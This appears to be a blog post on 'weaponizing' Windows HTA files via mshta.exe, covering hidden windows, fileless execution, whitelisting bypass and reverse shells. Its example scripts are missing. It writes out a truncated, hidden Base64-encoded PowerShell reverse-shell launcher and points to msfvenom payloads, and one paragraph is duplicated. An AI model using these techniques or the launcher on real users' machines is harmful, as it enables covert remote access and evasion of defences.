# Weaponizing HTA

[![Logo](../../assets/7cfc948292fc.png)Weaponizing HTAMedium](https://medium.com/@shwajsophia/weaponizing-hta-84f2d4420f79)

HTA or HTML application is a dynamic HTML , basically the same as a regular HTML page, except that it is run using mshta.exe and supports extra scripting languages like VBS, JScripts or even ActiveX. This type of file can provide full access to whoever uses it, because it runs in a full trust mode and allows different features. Mshta.exe is a software to execute the HTA files automatically, it’s default on internet explorer and windows, so the file can be executed by itself in this browser…

So…. Can HTA files be dangerous???
If somebody used an HTA file for malicious purposes and convinced the naive user to click through two warnings, a malicious code (even a reverse shell) can run on the user’s computer, without needing an exploit or bypassing any of the latest mitigations.

HTA files are executed using mshta.exe, a legitimate Windows process that is part of the operating system. Because msha.exe is trusted and used for legitimate purposes, it often bypasses security controls like application whitelisting and behavior-based detection systems.

![](../../assets/c9662ee49c1c.png)

Why HTA can be dangerous? If somebody used an HTA file for malicious purposes and convinced the naive user to click through two warnings, a malicious code (even a reverse shell) can run on the user’s computer, without needing an exploit or bypassing any of the latest mitigations.
HTA files are executed using mshta.exe, a legitimate Windows process that is part of the operating system. Because msha.exe is trusted and used for legitimate purposes, it often bypasses security controls like application whitelisting and behavior-based detection systems.

- Bypassing restrictions
- High privileges
- Silent runs
- File-Less runs
- Easy language and no compiling

#### Example for basic HTA file that just opens the calendar:

The Wscript.shell command is used in scripting languages like VBS, JScript to create an instance of the object that provides a powerful interface for interactions with the Windows operating system, allowing the script to perform various tasks such as running programs.

So in this HTA we basically create a variable with a name of an executable and run it with the Wscript.

### Hidden HTA:

We can run HTA that will not be visible, which can help us stay “silent” and the user won’t notice any suspicious activity.

This HTA is very similar to the previous, here we also use Wscript.shell. There won’t be any visible window, due to the “visible” variable. The “another.hta” file will run invisibly whenever somebody runs this script.

### File-Less HTA:

This technique allows us to not leave any footprints on the disk, because the HTA will stay in the memory.

In a traditional attack, a HTA file would be dropped onto the disk and then executed. However, in a file-less attack, the code is executed directly in memory without creating a file on disk. This makes it harder for traditional antivirus and security tools to detect the attack.

How it works? mshta.exe is capable of executing JavaScript code directly. This means that wen can use a JavaScript URI to directly execute code into mshta.exe, without needing a physical HTA file.

A small script that opens a calendar without, but what if we wanted to run something else?

In this particular script we used, there is also the file-less technique, to not leave footprints, and also bypassing the possible restriction to run powershell.exe scripts.

### Remote Shells with HTA files:

This is a very simple example of a HTA script that opens a remote shell.

If we want something more complicated, we can create a file that is executing a Base64-encoded PowerShell command that sets up a reverse shell:
powershell -nop -w hidden -e “ & \_ “JABzAGUAdQByAGkAdAA9ACJodHRwOi8vPHlvdXItc2”

The reverse shell we can prepare with msfvenom, like “shell\_reverse\_tcp” and then encode it.

Tadaaaaaa

![](../../assets/389b60c52293.png)
